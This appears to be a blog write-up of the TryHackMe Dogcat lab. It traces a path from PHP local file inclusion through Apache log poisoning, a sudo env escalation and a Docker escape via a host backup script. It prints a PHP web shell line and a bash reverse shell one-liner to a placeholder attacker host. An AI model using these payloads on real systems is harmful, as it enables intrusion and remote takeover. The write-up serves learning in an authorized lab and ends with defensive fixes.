---
title: "Dogcat – From Local File Inclusion to Docker Escape"
date: 2026-12-13T00:00:00+02:00
author: "Roee"
description: "How I went from a PHP gallery to a Docker escape in TryHackMe's Dogcat room."
tags:
  - TryHackMe
  - LFI
  - PHP
  - Log Poisoning
  - RCE
  - Linux
  - Privilege Escalation
  - Docker
  - Container Security
categories:
  - Writeups
  - Web Application Security
draft: false
showToc: true
---

[Dogcat](https://tryhackme.com/room/dogcat) is a TryHackMe room that starts with a PHP gallery and ends with a Docker escape. Here's how I got all four flags.

## Reconnaissance

I started with an Nmap service scan. This is the command I ran, with the lab address replaced by a placeholder.

```bash
nmap -sV LAB_IP
```

SSH was open on port 22 (OpenSSH 7.6p1) and HTTP on port 80 (Apache 2.4.38). I went straight to the website since it didn't require a login.

{{< figure src="images/service-enumeration.png" link="images/service-enumeration.png" alt="Nmap service table listing OpenSSH and Apache on TCP ports 22 and 80" caption="Nmap service scan." >}}

## Web Enumeration and LFI

The site had two buttons, one for dogs and one for cats. When I clicked the dog button, I noticed `view=dog` in the URL. Here's what a normal gallery request looks like, with the host replaced.

```http
GET /?view=dog HTTP/1.1
Host: LAB_IP
```

I wondered whether `view` was picking a file. One of my early probes got the message “Sorry, only dogs or cats are allowed.” I wanted to see what the app was actually checking.

{{< figure src="images/input-rejected.png" alt="Dogcat gallery buttons above the message Sorry, only dogs or cats are allowed" caption="The response to an early file inclusion probe." >}}

I used a PHP stream filter to get the page source as Base64, then decoded it in Burp Suite Decoder. The filter changed how PHP read the source so it came back as text. In the decoded code, the check just looked for `dog` or `cat` somewhere in `view`. The app also let the request override the default `.php` extension before passing the path to `include()`.

{{< figure src="images/decoded-php-source.png" alt="Decoded PHP source showing the application passing the request-derived path to include" caption="The include call I found in Burp Suite Decoder." >}}

The substring check never verified which file the path resolved to. I confirmed I could read outside the gallery when the response returned `/etc/passwd`.

## Apache Log Poisoning

I remembered the Apache banner from the scan and checked whether the app could read its access log. It could. I could see values from the `User-Agent` header in the entries.

```bash
<?php system($_GET['cmd']); ?>
```

{{< figure src="images/apache-access-log.png" link="images/apache-access-log.png" alt="Two Apache access log entries with cURL User-Agent values" caption="The access log included client-supplied User-Agent values." >}}

That made the log interesting. PHP was using `include()`, so it could interpret PHP code in the file it loaded. I tested whether that would happen with the log. When `whoami` came back as `www-data`, I knew I had command execution.

{{< figure src="images/web-command-output.png" alt="Application response showing www-data in an Apache log entry" caption="The response returned www-data." >}}

## Getting a Shell

I used `bash -c` so Bash would handle the redirections. The web app could pass the command to `/bin/sh`, which may reject Bash-specific syntax. I URL-encoded the command so characters like `&` stayed inside the query parameter value instead of being treated as separators.

```bash
bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
```

I got a reverse shell as `www-data` and landed in `/var/www/html`. I ran `ls` and spotted `flag.php`. That was flag one. I found the second flag one directory up in `/var/www`. Both were readable as `www-data`.

{{< figure src="images/web-service-shell.png" alt="Shell as www-data in /var/www/html with flag.php in the directory listing" caption="The first shell and the first flag file." >}}

{{< figure src="images/second-flag.png" alt="Shell as www-data listing the second flag file in /var/www, with the filename suffix masked" caption="I found the second flag file one directory up, in /var/www." >}}

## Privilege Escalation

I checked what `www-data` could run through sudo.

```bash
sudo -l
```

The output showed that `/usr/bin/env` could run as root without a password. Since `env` can launch other programs, that rule was enough to get a root shell. I checked with `whoami` and found the third flag in `/root`.

{{< figure src="images/passwordless-sudo-rule.png" alt="Sudo output showing a passwordless root rule for /usr/bin/env" caption="The sudo rule for www-data." >}}

{{< figure src="images/container-root-shell.png" alt="Terminal showing whoami returning root and flag3.txt in /root" caption="Root and the third flag file." >}}

## Docker Escape

I had three flags and a root shell, but I couldn't find the last flag. While looking around the filesystem, I ran `ls -la` at the root of the filesystem and noticed `/.dockerenv`. That explained why I was stuck. My root shell was inside a Docker container, so I still had to figure out how it connected to the host.

{{< figure src="images/docker-environment.png" alt="Root directory listing highlighting .dockerenv" caption="The file that gave away the Docker container." >}}

I found `backup.sh` and `backup.tar` in `/opt/backups`. The script referred to `/root/container`, and the archive looked recently updated. I could change the script from inside the container, so I suspected a backup job outside the container might be picking it up.

{{< figure src="images/backup-directory.png" alt="Listing of /opt/backups with backup.sh and backup.tar" caption="The backup files in /opt/backups." >}}

{{< figure src="images/backup-script.png" alt="Original backup script referencing /root/container" caption="The original script pointed to /root/container." >}}

After I changed the script, I waited. A new shell connected, and `ls` showed both a `container` directory and `flag4.txt`. I read the last flag there. That fit my theory about the backup job. I didn't verify what scheduled the job, which account it ran under, or how the directory was mounted.

{{< figure src="images/final-shell.png" alt="Final shell directory listing containing container and flag4.txt" caption="The fourth flag file in the new shell." >}}

## Final Thoughts

I finished with **4/4 flags**. The turning point was spotting `/.dockerenv`. Once I knew where my shell was running, the backup script became my best lead for the last flag.

I'd fix the gallery by mapping the two buttons to fixed files and keeping the access log out of reach of the PHP process. I'd also remove the sudo rule for `env` and keep any script run by the host somewhere the container can't write to.

I worked through Dogcat in an authorized TryHackMe lab.
